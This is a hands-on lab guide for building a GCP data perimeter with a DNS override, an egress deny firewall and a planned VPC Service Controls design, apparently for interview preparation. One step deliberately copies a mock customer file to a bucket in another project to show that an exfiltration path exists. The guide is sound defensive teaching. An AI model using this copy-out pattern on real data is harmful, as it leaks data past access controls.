# Phase 3 — Data perimeter (VPC Service Controls: half built, half designed)

## What you are building, in plain words
**Exfiltration** = data leaving where it should stay. IAM can't stop it on its own: if team-a's agent
may *read* customer data and may *write* to some bucket, it can copy one into the other — and that
bucket might be in an attacker's project. Two layers fight this:

| Layer | What it controls | Built here? |
|---|---|---|
| **Network** (DNS + egress firewall) | Which **IPs** a workload may talk to: only Google APIs (restricted VIP) + private 10.x | ✅ **Enforced** — `stacks/30-data-perimeter` |
| **VPC Service Controls** | Which **projects** data may move between, per Google API, whoever's token is used | ⚠️ **Designed + planned, not applied** — `designs/vpc-sc` (needs an org) |

The network layer has a blind spot: `storage.googleapis.com` is the same IP for *our* bucket and an
*attacker's* bucket. You'll prove that blind spot, then show how the perimeter closes it.

```
   team-a VM / agent ──► restricted.googleapis.com (199.36.153.4/30) ──► BigQuery, Storage, Gemini...
        │                        ▲ DNS override (private zone)              │
        │                                                                    ├─ team-a bucket   ✅
        ├──► example.com  ✖ egress deny (even with NAT)                     └─ attacker bucket ✅ ← network can't tell
        │                                                                       VPC-SC perimeter: ✖
```

| Piece | GCP service | Data-engineering analogy |
|---|---|---|
| Private DNS zone `googleapis.com` → restricted VIP | Cloud DNS | Pointing a hostname at a private endpoint |
| Egress allow-list + deny-all (logged) | VPC firewall | Outbound allow-list on a DB server |
| Perimeter `tenant_team_a` (dry run) | VPC-SC / Access Context Manager | "Data may not leave this warehouse account", enforced by the cloud |

## Steps

**1. Branch + bootstrap (you, by hand)**
```bash
cd ~/AgenticAI/gcp-gemini-enterpise-for-agents && git fetch && git checkout phase-3-vpc-sc && git pull
cd terraform/bootstrap && terraform plan   # expect: 1 to add (dns.admin on team-a)
terraform apply && cd ../..
```

**2. PR → plan → merge → approve**
`30-data-perimeter`: **`Plan: 7 to add`** (DNS API, zone, 2 records, 3 firewall rules). Others: no changes.
(`terraform/designs/` is not in `stacks/`, so the pipeline ignores it.) Then `git checkout master && git pull`.

## Proof 1 — the network layer works

**3. A VM running AS team-a's agent, plus an "attacker" bucket outside team-a**
```bash
SA=sa-agent-team-a@agentplat-team-a-ab838.iam.gserviceaccount.com
gcloud compute instances create test-vm --project=agentplat-team-a-ab838 --zone=us-central1-a \
  --machine-type=e2-micro --subnet=snet-team-a-us-central1 --no-address --tags=iap-ssh \
  --service-account="$SA" --scopes=cloud-platform --image-family=debian-12 --image-project=debian-cloud

BUCKET=gs://agentplat-platform-ab838-exfil-test
gcloud storage buckets create $BUCKET --project=agentplat-platform-ab838 --location=us-central1 --uniform-bucket-level-access
gcloud storage buckets add-iam-policy-binding $BUCKET --member="serviceAccount:$SA" --role=roles/storage.objectCreator
gcloud compute ssh test-vm --project=agentplat-team-a-ab838 --zone=us-central1-a --tunnel-through-iap
```

**4. Inside the VM — predict first**
```bash
getent hosts storage.googleapis.com                       # expect 199.36.153.4-7 (our DNS override)
curl -s -o /dev/null -w "google api: %{http_code}\n" https://storage.googleapis.com/storage/v1/b
#   any HTTP code (e.g. 400/401) = reachable. A timeout would mean blocked.
curl -s -m 8 -o /dev/null -w "internet: %{http_code}\n" https://example.com || echo "internet: BLOCKED"
```
Optional: in Cloud Shell run `bash scripts/session.sh up nat-team-a`, retry example.com → **still
blocked**. The firewall wins over NAT. Then `session.sh down nat-team-a`.

**5. The blind spot — exfiltration that the network allows**
```bash
echo "customer list: alice, bob" > leak.txt
gcloud storage cp leak.txt gs://agentplat-platform-ab838-exfil-test/
exit
```
It **succeeds**: valid identity, valid IAM grant, allowed IP. Nothing in your network can see that the
bucket belongs to another project.

**6. Evidence: what the firewall blocked**
```bash
gcloud logging read 'logName="projects/agentplat-team-a-ab838/logs/compute.googleapis.com%2Ffirewall"' \
  --project=agentplat-team-a-ab838 --limit=5 --freshness=1h \
  --format="table(timestamp, jsonPayload.connection.dest_ip, jsonPayload.disposition)"
```
(Firewall logs can take a few minutes to appear.)

## Proof 2 — the perimeter that would stop it (design)

**7. Validate and plan the VPC-SC design**
```bash
cd terraform/designs/vpc-sc
terraform init -backend=false
terraform validate                          # schema and syntax: real check
terraform plan -var-file=poc.tfvars         # expect: 2 to add (access policy + perimeter)
rm -rf .terraform .terraform.lock.hcl && cd ~/AgenticAI/gcp-gemini-enterpise-for-agents
```
Don't `apply` — it fails without an organization.

**8. Walk the leak through the design** (this *is* the interview question). Open
[terraform/designs/vpc-sc/main.tf](../../terraform/designs/vpc-sc/main.tf) and answer:
1. Which line makes the `cp` in step 5 fail once enforced? *(hint: restricted_services + resources + no
   storage egress rule)*
2. What would the error look like? *(`Request is prohibited by organization's policy`, with a
   `vpcServiceControlsUniqueIdentifier` you look up in the audit logs)*
3. Why is there an **egress** rule for BigQuery? *(the view reads `bigquery-public-data`, outside the fence)*
4. Why **dry run** first? *(exactly to discover flows like #3 before they break production)*

**9. Clean up**
```bash
gcloud compute instances delete test-vm --project=agentplat-team-a-ab838 --zone=us-central1-a --quiet
gcloud storage rm -r gs://agentplat-platform-ab838-exfil-test
bash scripts/end-of-day.sh
```

## Interview sound-bite
"IAM decides who can access data; it can't stop an authorised identity copying data somewhere it
shouldn't go. I layer two controls. At the network layer, tenant workloads resolve Google APIs to
restricted.googleapis.com and an egress deny-all blocks everything else, logged. That still can't tell
our bucket from an attacker's, so the second layer is a VPC Service Controls perimeter per tenant:
restricted services, an ingress rule for the CI identity, an egress rule for the public dataset we
read. I roll it out in dry-run mode first, review violation logs, then enforce. In this POC the
perimeter is written and planned but not applied, because it needs an organization."

## Gotchas
- Egress deny-all also blocks Docker Hub, PyPI etc. — Phase 5 workloads must pull images from
  Artifact Registry (and need a `pkg.dev` DNS entry pointing at the restricted VIP).
- The restricted VIP serves **only** VPC-SC-supported APIs; anything else fails from team-a's VPC.
- Perimeters protect **projects**, not networks. VPC-SC + network controls are complementary.
